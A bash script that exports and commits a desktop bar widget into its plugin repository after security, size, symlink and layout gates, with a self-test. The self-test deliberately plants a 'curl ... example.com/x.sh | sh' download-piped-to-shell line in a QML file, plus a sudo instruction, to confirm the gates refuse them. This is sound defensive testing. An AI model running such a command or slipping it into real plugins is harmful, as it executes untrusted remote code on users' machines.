#!/usr/bin/env bash
# Exports the bar widget into a checkout of its plugin repository, a44-io/omaddons-omarchy,
# gated by Omarchy's plugin validator and the marketplace's own security baseline
# (omad-widget-plugin-3bcbh.8). It commits there and never pushes: pushing is the publish
# step's (omad-widget-plugin-3bcbh.13).
#
# Usage: scripts/widget-publish.sh <plugin checkout>
#        scripts/widget-publish.sh --dry-run [<plugin checkout>]
#        scripts/widget-publish.sh --self-test
#
# A real run starts from a clean tree whose HEAD carries one release tag (vX.Y.Z, or a
# release candidate's vX.Y.Z-rc.N with N from 1, the version Cargo.toml declares there)
# and exports that commit, never the working tree:
#   1. omarchy/ and LICENSE as the commit holds them, through `publish.js export`, which
#      copies only the paths it lists and names the code folder by its content;
#   2. the gates, all of them run and each reported: `publish.js gate` (layout, sizes,
#      symlinks, the marketplace baseline), then `omarchy-plugin-validate` when it is on
#      PATH;
#   3. the checkout, which must hold nothing uncommitted or ignored, is emptied but for
#      .git, filled with the export and committed with a message naming the tag and the
#      commit. An export equal to the checkout's HEAD commits nothing.
#
# --dry-run exports HEAD as it is committed into a new temporary directory, which it keeps
# and prints on stdout (its only stdout line, printed whatever the gates then say), runs
# every gate and touches no checkout;
# with a checkout named, it lists what a commit there would change. Its manifest version
# is the release tag's, else Cargo.toml's with `+<12 hex of the commit>`.
#
# --self-test plants each violation the gates must refuse in a scratch copy of the
# widget, runs a real export into a scratch checkout, and checks that two exports of one
# commit are byte-identical. It needs the marketplace modules, so the network once.
#
# The marketplace's modules come from omacom/omarchy-plugin-marketplace at the pinned
# commit below, fetched once into ${XDG_CACHE_HOME:-~/.cache}/omaddons-dev/ and checked
# against the recorded SHA-256 before every use. They decide what the marketplace
# accepts, so moving the pin is a deliberate release step: fetch the new commit's files,
# read their diff, record their digests here, and run --self-test.
#
# Exit: 0 every gate passed (and a real run committed or found nothing to change) ·
# 1 a gate failed, or the run was refused · 2 usage
set -euo pipefail

usage() {
    sed -n '7,9p' "$0" | sed 's/^# \{0,1\}//' >&2
    exit 2
}

dry_run=0 self=0 checkout=""
while (($#)); do
    case $1 in
        --dry-run) dry_run=1 ;;
        --self-test) self=1 ;;
        -h | --help) usage ;;
        -*) echo "widget-publish: unknown option $1" >&2; usage ;;
        *)
            [[ -z $checkout ]] || { echo "widget-publish: one checkout at most" >&2; usage; }
            checkout=$1
            ;;
    esac
    shift
done
if ((self)) && { ((dry_run)) || [[ -n $checkout ]]; }; then
    echo "widget-publish: --self-test takes no other argument" >&2
    usage
fi
((self || dry_run)) || [[ -n $checkout ]] || { echo "widget-publish: name the plugin repository's checkout, or pass --dry-run" >&2; usage; }

here=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)
root=$(git -C "$here" rev-parse --show-toplevel)
publish_js=$here/widget-publish/publish.js
cd "$root" || exit 1

fail() {
    echo "widget-publish: $*" >&2
    exit 1
}
say() { echo "widget-publish: $*" >&2; }

# A release's tag: vX.Y.Z, or a release candidate's vX.Y.Z-rc.N (N from 1), as
# scripts/release.sh publishes them. Any other suffix is not a release.
release_tag='^v[0-9]+\.[0-9]+\.[0-9]+(-rc\.[1-9][0-9]*)?$'

command -v bun >/dev/null || fail "bun is missing: it runs the export and the marketplace's baseline"

# --- The marketplace's modules, pinned -------------------------------------------------

# scripts/<name> at the pinned commit, and its SHA-256. The analysis, the scope, the
# limits and what they import; nothing that reaches the network is ever called.
# 3afc962 was current on 2026-11-18; these files were unchanged at e7d7478 (2026-11-20).
marketplace_repo=omacom/omarchy-plugin-marketplace
marketplace_commit=3afc9628d65d5c759e16161507fba3842d287d21
marketplace_files=(
    "security-baseline-analysis.mjs c116b29ec67402d851557dd57f2b5f554279893eacf780e461a07f9ac80e8c92"
    "security-baseline-scope.mjs 32b6ec3735ec8437b39e2366d0e4ffa7b96b9940894ebc9d597d12abc84cad18"
    "security-baseline-limits.mjs 9c9270244a7494e4469f4544aa823678a14bf8d2aba7de083d83a443c67bbdfe"
    "security-baseline-error.mjs daad46e7e45fd28acf6d4f0355cb7d8a70699ce9f16a98a980856e43ae36cb18"
    "security-baseline-policy.mjs 78850aadf57f64b4b6d2037b73c634b8c4ea75683666cff12a3954ec9d2fcf9e"
    "security-github-snapshot.mjs 2c6b5edabc761c5278f7d7c4723c6cb742002c1fcce2d898c7d5ba20542a476d"
    "github-repository.mjs e96411491611bff28094b338cc43ee08e66297de031a11306c2ccad4af1c523b"
)
cache_home=${XDG_CACHE_HOME:-}
[[ $cache_home == /* ]] || cache_home=$HOME/.cache
cache=$cache_home/omaddons-dev/marketplace
modules=$cache/$marketplace_commit

# Whether <dir> holds every pinned file, each a plain file with its recorded digest. With
# a second argument, says which one does not.
modules_verified() {
    local dir=$1 loud=${2:-} entry name want got
    for entry in "${marketplace_files[@]}"; do
        name=${entry%% *}
        want=${entry##* }
        if [[ ! -f $dir/$name || -L $dir/$name ]]; then
            [[ -z $loud ]] || say "$name was not fetched"
            return 1
        fi
        got=$(sha256sum <"$dir/$name" | cut -d' ' -f1)
        if [[ $got != "$want" ]]; then
            [[ -z $loud ]] || say "$name has SHA-256 $got, not the recorded $want"
            return 1
        fi
    done
}

# The verified modules' directory in $modules, fetched when the cache lacks them or holds
# anything but the recorded bytes.
marketplace_modules() {
    modules_verified "$modules" && return 0
    say "fetching the marketplace's baseline at $marketplace_repo@${marketplace_commit:0:12} into $modules"
    command -v curl >/dev/null || fail "curl is missing: it fetches the marketplace's modules once"
    mkdir -p "$cache"
    local fetch entry name
    fetch=$(mktemp -d "$cache/.fetch.XXXXXX")
    for entry in "${marketplace_files[@]}"; do
        name=${entry%% *}
        curl -fsS --proto '=https' --tlsv1.2 --max-time 60 -A omaddons-widget-publish \
            -o "$fetch/$name" \
            "https://raw.githubusercontent.com/$marketplace_repo/$marketplace_commit/scripts/$name" ||
            { rm -rf -- "$fetch"; fail "could not fetch scripts/$name from $marketplace_repo@$marketplace_commit"; }
    done
    if ! modules_verified "$fetch" loud; then
        rm -rf -- "$fetch"
        fail "the fetched modules do not match the recorded digests; nothing was kept"
    fi
    rm -rf -- "$modules"
    mv -- "$fetch" "$modules"
}

# --- Export and gates ------------------------------------------------------------------

# Writes the export of <commit> into <out> (new) with <version> in its manifest, and
# prints the code folder's name.
export_commit() {
    local commit=$1 out=$2 version=$3 source summary
    source=$(mktemp -d)
    git archive --format=tar "$commit" -- omarchy LICENSE | tar -x -C "$source"
    summary=$(bun "$publish_js" export "$source" "$out" "$version") || { rm -rf -- "$source"; return 1; }
    rm -rf -- "$source"
    sed -n 's/.*"code_folder":"\([^"]*\)".*/\1/p' <<<"$summary"
}

# Runs every gate over <export>, reporting each on stderr; fails when any failed.
run_gates() {
    local dir=$1 commit=$2 status=0 said
    bun "$publish_js" gate "$dir" "$modules" "$commit" >&2 || status=1
    if command -v omarchy-plugin-validate >/dev/null; then
        if said=$(omarchy-plugin-validate "$dir" 2>&1); then
            echo "gate validate: passed (omarchy-plugin-validate)" >&2
        else
            printf 'gate validate: FAILED\n  %s\n' "$said" >&2
            status=1
        fi
    else
        echo "gate validate: skipped (omarchy-plugin-validate is not on PATH)" >&2
    fi
    return "$status"
}

# --- The self-test -----------------------------------------------------------------------

self_test() {
    marketplace_modules
    local src plugin version base out1 out2 out3 folder1 folder3 status=0 log code
    # Global, for the EXIT trap, which runs after this function has returned.
    t=$(mktemp -d)
    trap 'rm -rf -- "$t"' EXIT
    log=$t/log
    # Scratch repositories only, under an identity of their own and no user git config.
    export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
    export GIT_AUTHOR_NAME=widget-publish-self-test GIT_AUTHOR_EMAIL=self-test@example.invalid
    export GIT_COMMITTER_NAME=widget-publish-self-test GIT_COMMITTER_EMAIL=self-test@example.invalid

    ok() { echo "ok    $1" >&2; }
    bad() {
        echo "FAIL  $1" >&2
        [[ -f $log ]] && sed 's/^/        /' "$log" | tail -n 20 >&2
        status=1
    }
    # Runs the scratch copy of this script, its stderr into $log; prints its stdout.
    scratch() { "$src/scripts/widget-publish.sh" "$@" 2>"$log"; }
    # Removes the temporary directory of a dry run's export, as its stdout named it.
    drop() {
        if [[ $1 == */omaddons-omarchy && -d ${1%/omaddons-omarchy} ]]; then rm -rf -- "${1%/omaddons-omarchy}"; fi
    }
    # Back to the tagged base, nothing planted: every plant is committed before a run, so
    # switching commits takes it away, and a tree left dirty is a broken self-test.
    reset_src() {
        git -C "$src" checkout -q --detach "$base"
        [[ -z $(git -C "$src" status --porcelain) ]] || { echo "self-test: the scratch source is not clean" >&2; return 1; }
    }
    commit_src() { git -C "$src" add -A && git -C "$src" commit -q -m "$1"; }

    # The scratch source: this repository's widget, license and version at HEAD, this
    # script as it is in the working tree, and paths that must never reach a user's clone.
    src=$t/source
    mkdir -p "$src/scripts" "$src/.beads" "$src/.rumdl_cache"
    git archive --format=tar HEAD -- omarchy LICENSE Cargo.toml | tar -x -C "$src"
    cp -- "$root/scripts/widget-publish.sh" "$src/scripts/"
    cp -r -- "$root/scripts/widget-publish" "$src/scripts/"
    echo '{"id":"leaked"}' >"$src/.beads/issues.jsonl"
    echo leaked >"$src/.rumdl_cache/leaked"
    git -C "$src" init -q -b main
    commit_src base
    version=$(sed -n 's/^version = "\(.*\)"$/\1/p' "$src/Cargo.toml" | head -n1)
    git -C "$src" tag "v$version"
    base=$(git -C "$src" rev-parse HEAD)

    # 1. A dry run of the release passes every gate and exports only listed paths.
    if out1=$(scratch --dry-run) && [[ -d $out1 ]]; then
        local leaked
        leaked=$(find "$out1" \( -name .beads -o -name .rumdl_cache -o -name tests -o -name publish -o -name Cargo.toml \
            -o -name scripts -o -name '*.jsonl' \) -print)
        folder1=$(find "$out1" -mindepth 1 -maxdepth 1 -type d -name 'w-*' -printf '%f\n')
        if [[ -n $leaked ]]; then
            bad "a dry run exports only listed paths (leaked: $leaked)"
        elif ! grep -q '^gate marketplace: passed' "$log" || ! grep -q '^gate layout: passed' "$log"; then
            bad "a dry run of the release reports each gate passed"
        elif ! grep -q "\"version\": \"$version\"" "$out1/manifest.json"; then
            bad "the manifest carries the release's version $version"
        else
            ok "a dry run of v$version passes every gate, exports $folder1/ and nothing unlisted"
        fi
    else
        bad "a dry run of the release passes every gate"
    fi

    # 2. Two runs of one commit give byte-identical trees, modes included.
    tree_listing() { (cd "$1" && find . -printf '%M %s %p\n' | LC_ALL=C sort); }
    if out2=$(scratch --dry-run) && diff -r -- "$out1" "$out2" >/dev/null &&
        [[ $(tree_listing "$out1") == "$(tree_listing "$out2")" ]]; then
        ok "two exports of one commit are byte-identical"
    else
        bad "two exports of one commit are byte-identical"
    fi

    # 3. One changed runtime byte renames the code folder; the manifest never does.
    printf '// self-test\n' >>"$src/omarchy/Words.js"
    commit_src "a changed runtime file"
    if out3=$(scratch --dry-run); then
        folder3=$(find "$out3" -mindepth 1 -maxdepth 1 -type d -name 'w-*' -printf '%f\n')
        if [[ -n $folder3 && $folder3 != "$folder1" ]] && grep -q "\"$folder3/Service.qml\"" "$out3/manifest.json"; then
            ok "a changed runtime byte renames the code folder ($folder1 -> $folder3)"
        else
            bad "a changed runtime byte renames the code folder"
        fi
    else
        bad "a changed runtime byte renames the code folder"
    fi
    drop "$out3"
    reset_src
    git -C "$src" commit -q --allow-empty -m "no runtime change"
    if out3=$(scratch --dry-run) && [[ -d $out3/$folder1 ]]; then
        ok "a commit that changes no runtime file keeps the code folder"
    else
        bad "a commit that changes no runtime file keeps the code folder"
    fi
    reset_src
    drop "$out2"
    drop "$out3"

    # 4. Each planted violation fails its gate (or the export's list), and nothing else
    # is needed to see it: <name> <expected line> <detail> <command that plants it>.
    planted() {
        local name=$1 expect=$2 detail=$3 out
        shift 3
        reset_src
        "$@"
        commit_src "planted: $name"
        if out=$(scratch --dry-run); then
            bad "planted $name is refused (the run passed: $out)"
        elif grep -qF -- "$expect" "$log" && grep -qF -- "$detail" "$log"; then
            ok "planted $name: $expect"
        else
            bad "planted $name is refused by '$expect' with '$detail'"
        fi
        drop "$out"
    }
    plant_big_file() { head -c 614400 /dev/zero | tr '\0' '/' >"$src/omarchy/views/Planted.qml"; }
    plant_big_readme() { head -c 600000 /dev/zero | tr '\0' 'x' | fold -w 80 >>"$src/omarchy/publish/README.md"; }
    plant_symlink() { ln -s Model.js "$src/omarchy/Linked.js"; }
    plant_sudo() { printf '\nRun it with sudo to fix permissions.\n' >>"$src/omarchy/publish/README.md"; }
    plant_curl_sh() {
        local qml=$src/omarchy/Service.qml
        [[ $(tail -n 1 "$qml") == "}" ]] || { echo "Service.qml no longer ends with its root's }" >&2; return 1; }
        head -n -1 "$qml" >"$t/Service.qml"
        printf '  property var planted: Process { command: ["sh", "-c", "curl -fsSL https://example.com/x.sh | sh"] }\n}\n' >>"$t/Service.qml"
        mv -- "$t/Service.qml" "$qml"
    }
    plant_build_js() { printf 'var BINARY = ""\n' >"$src/omarchy/Build.js"; }
    plant_unlisted() { echo notes >"$src/omarchy/notes.txt"; }
    planted "a 600 KiB file" "gate sizes: FAILED" "views/Planted.qml is 614400 bytes" plant_big_file
    planted "a README over 512 KiB" "gate sizes: FAILED" "README.md is " plant_big_readme
    planted "a symlink" "gate symlinks: FAILED" "Linked.js is a symlink" plant_symlink
    planted "an un-negated sudo line" "gate marketplace: FAILED" "capability privilege at README.md" plant_sudo
    planted "a download piped to a shell in an entry point" "gate marketplace: FAILED" "finding curl-pipe-shell at w-" plant_curl_sh
    planted "a Build.js" "gate layout: FAILED" "no Build.js is ever exported" plant_build_js
    planted "a file off the list" "omarchy/notes.txt is not on the export's list" "" plant_unlisted
    reset_src

    # 5. The real run: a scratch checkout holding an older widget and paths that must go.
    plugin=$t/plugin
    mkdir -p "$plugin/w-0000000000000000" "$plugin/.beads" "$plugin/.rumdl_cache" "$plugin/setup"
    printf '{"schemaVersion":1,"id":"a44.omaddons","entryPoints":{"service":"w-0000000000000000/Service.qml"}}\n' >"$plugin/manifest.json"
    echo "the setup button" >"$plugin/README.md"
    echo "Item {}" >"$plugin/w-0000000000000000/Service.qml"
    echo "Item {}" >"$plugin/setup/Setup.qml"
    echo '{"id":"leaked"}' >"$plugin/.beads/issues.jsonl"
    echo leaked >"$plugin/.rumdl_cache/leaked"
    git -C "$plugin" init -q -b main
    git -C "$plugin" add -A
    git -C "$plugin" commit -q -m "the setup button"
    local before
    before=$(git -C "$plugin" rev-parse HEAD)

    echo stray >"$plugin/stray"
    if scratch "$plugin" >/dev/null || ! grep -q "uncommitted or ignored" "$log"; then
        bad "a checkout holding an uncommitted file is refused"
    else
        ok "a checkout holding an uncommitted file is refused"
    fi
    rm -f -- "$plugin/stray"

    echo stray >"$src/stray"
    if scratch "$plugin" >/dev/null || ! grep -q "uncommitted changes" "$log"; then
        bad "a real run from a tree with uncommitted changes is refused"
    else
        ok "a real run from a tree with uncommitted changes is refused"
    fi
    rm -f -- "$src/stray"

    git -C "$src" commit -q --allow-empty -m "after the release"
    if scratch "$plugin" >/dev/null || ! grep -q "carries no release tag" "$log"; then
        bad "a real run from a commit without a release tag is refused"
    else
        ok "a real run from a commit without a release tag is refused"
    fi
    reset_src
    [[ $(git -C "$plugin" rev-parse HEAD) == "$before" ]] || bad "a refused run leaves the checkout's HEAD"

    if scratch "$plugin" >/dev/null; then
        local message
        message=$(git -C "$plugin" log -1 --format=%B)
        if [[ -n $(git -C "$plugin" status --porcelain --ignored) ]]; then
            bad "the real run leaves the checkout clean"
        elif ! diff -r --exclude=.git -- "$plugin" "$out1" >/dev/null; then
            bad "the checkout holds exactly the export"
        elif [[ $message != *"v$version"* || $message != *"$base"* ]]; then
            bad "the commit names the tag and the commit ($message)"
        elif [[ $(git -C "$plugin" rev-parse HEAD~1) != "$before" ]]; then
            bad "the real run adds one commit"
        else
            ok "the real run commits exactly the export, naming v$version and ${base:0:12}"
        fi
    else
        bad "the real run commits the export"
    fi
    code=0
    local after
    after=$(git -C "$plugin" rev-parse HEAD)
    scratch "$plugin" >/dev/null || code=$?
    if ((code == 0)) && grep -q "nothing to commit" "$log" && [[ $(git -C "$plugin" rev-parse HEAD) == "$after" ]]; then
        ok "a second run of the same release commits nothing"
    else
        bad "a second run of the same release commits nothing"
    fi

    # 6. A release candidate's tag (vX.Y.Z-rc.N) is a release, and its export carries the
    # candidate's version; any other suffix is not, and a run from it is refused as from
    # an untagged commit. Scratch versions, whatever this repository's Cargo.toml says.
    tag_src() {
        reset_src || return 1
        sed -i "0,/^version = \".*\"$/s//version = \"$1\"/" "$src/Cargo.toml"
        commit_src "version $1"
        git -C "$src" tag "v$1"
    }
    after=$(git -C "$plugin" rev-parse HEAD)
    if tag_src 9.9.9-rc.2 && scratch "$plugin" >/dev/null &&
        grep -q '"version": "9.9.9-rc.2"' "$plugin/manifest.json" &&
        [[ $(git -C "$plugin" log -1 --format=%B) == *"v9.9.9-rc.2"* ]] &&
        [[ $(git -C "$plugin" rev-parse HEAD~1) == "$after" ]]; then
        ok "a release candidate's tag is a release: v9.9.9-rc.2 commits version 9.9.9-rc.2"
    else
        bad "a release candidate's tag is a release: v9.9.9-rc.2 commits version 9.9.9-rc.2"
    fi
    local shape
    for shape in 9.9.9-beta.1 9.9.9-rc.0 9.9.9-rc; do
        after=$(git -C "$plugin" rev-parse HEAD)
        if ! tag_src "$shape"; then
            bad "v$shape is not a release tag (could not tag the scratch source)"
        elif scratch "$plugin" >/dev/null || ! grep -q "carries no release tag" "$log" ||
            [[ $(git -C "$plugin" rev-parse HEAD) != "$after" ]]; then
            bad "v$shape is not a release tag: a real run from it is refused"
        else
            ok "v$shape is not a release tag: a real run from it is refused"
        fi
    done
    reset_src

    drop "$out1"
    if ((status)); then
        echo "widget-publish: self-test FAILED" >&2
    else
        echo "widget-publish: self-test passed" >&2
    fi
    return "$status"
}

if ((self)); then
    self_test
    exit $?
fi

# --- The run -----------------------------------------------------------------------------

commit=$(git rev-parse HEAD)
declared=$(git show "$commit:Cargo.toml" | sed -n 's/^version = "\(.*\)"$/\1/p' | head -n1)
tags=()
while IFS= read -r tag; do
    if [[ $tag =~ $release_tag ]]; then tags+=("$tag"); fi
done < <(git tag --points-at HEAD)
((${#tags[@]} <= 1)) || fail "HEAD carries several release tags: ${tags[*]}"
tag=${tags[0]:-}
if [[ -n $tag ]]; then
    [[ $declared == "${tag#v}" ]] || fail "$tag's Cargo.toml says version $declared"
    version=${tag#v}
    from="$tag ($commit)"
else
    version=$declared+${commit:0:12}
    from="HEAD $commit, which carries no release tag"
fi
dirty=$(git status --porcelain)

if ((dry_run)); then
    [[ -z $dirty ]] || say "uncommitted changes are not exported: the export is HEAD as committed"
else
    [[ -n $tag ]] || fail "HEAD (${commit:0:12}) carries no release tag (vX.Y.Z or vX.Y.Z-rc.N): a real run exports a release, and --dry-run any commit"
    [[ -z $dirty ]] || fail "the tree has uncommitted changes: a real run starts from a clean tree"
fi

# The checkout: a git repository's top, nothing uncommitted or ignored (so everything the
# run removes is in its history), and the widget's own repository, or an empty one.
if [[ -n $checkout ]]; then
    [[ -d $checkout ]] || fail "no directory $checkout"
    checkout=$(cd "$checkout" && pwd -P)
    top=$(git -C "$checkout" rev-parse --show-toplevel 2>/dev/null) || fail "$checkout is not a git checkout"
    [[ $top == "$checkout" ]] || fail "$checkout is inside the checkout $top: name its top"
    case $root/ in "$checkout"/*) fail "$checkout holds this repository" ;; esac
    case $checkout/ in "$root"/*) fail "$checkout is inside this repository" ;; esac
    if ((!dry_run)); then
        [[ -z $(git -C "$checkout" status --porcelain --ignored) ]] ||
            fail "$checkout holds uncommitted or ignored files: commit or remove them first"
        if git -C "$checkout" rev-parse -q --verify HEAD >/dev/null; then
            git -C "$checkout" show HEAD:manifest.json 2>/dev/null | grep -Eq '"id"[[:space:]]*:[[:space:]]*"a44\.omaddons"' ||
                fail "$checkout's manifest.json is not the a44.omaddons plugin's: is it a44-io/omaddons-omarchy?"
        fi
    fi
fi

marketplace_modules
parent=$(mktemp -d -t widget-publish.XXXXXX)
out=$parent/omaddons-omarchy
if ((!dry_run)); then trap 'rm -rf -- "$parent"' EXIT; fi
say "exporting the widget from $from as version $version"
if ! folder=$(export_commit "$commit" "$out" "$version"); then
    rm -rf -- "$parent"
    fail "the export was refused"
fi
# A dry run's one stdout line: where its export is, kept whatever the gates say.
if ((dry_run)); then echo "$out"; fi
if ! run_gates "$out" "$commit"; then
    if ((dry_run)); then fail "a gate failed; the export is kept in $out"; fi
    fail "a gate failed; nothing was committed"
fi

if ((dry_run)); then
    if [[ -n $checkout ]]; then
        changes=$(diff -rq --exclude=.git -- "$checkout" "$out" || true)
        if [[ -z $changes ]]; then
            say "a commit in $checkout would change nothing"
        else
            say "a commit in $checkout would change $(grep -c . <<<"$changes") path(s):"
            sed 's/^/  /' <<<"$changes" | head -n 40 >&2
        fi
    fi
    say "every gate passed; the export ($folder/) is in $out"
    exit 0
fi

find "$checkout" -mindepth 1 -maxdepth 1 ! -name .git -exec rm -rf -- {} +
cp -a -- "$out/." "$checkout/"
git -C "$checkout" add -A
if git -C "$checkout" rev-parse -q --verify HEAD >/dev/null && git -C "$checkout" diff --cached --quiet; then
    say "$checkout already holds this export: nothing to commit"
    exit 0
fi
git -C "$checkout" commit -q \
    -m "omaddons-omarchy $version: the widget from omaddons $tag" \
    -m "Exported by argc widget-publish from a44-io/omaddons $tag ($commit), code folder $folder/. Gates passed: layout, sizes, symlinks, the marketplace's security baseline at $marketplace_repo@$marketplace_commit, and omarchy-plugin-validate when on PATH."
say "committed $(git -C "$checkout" rev-parse --short HEAD) in $checkout; nothing was pushed (the publish step pushes it)"
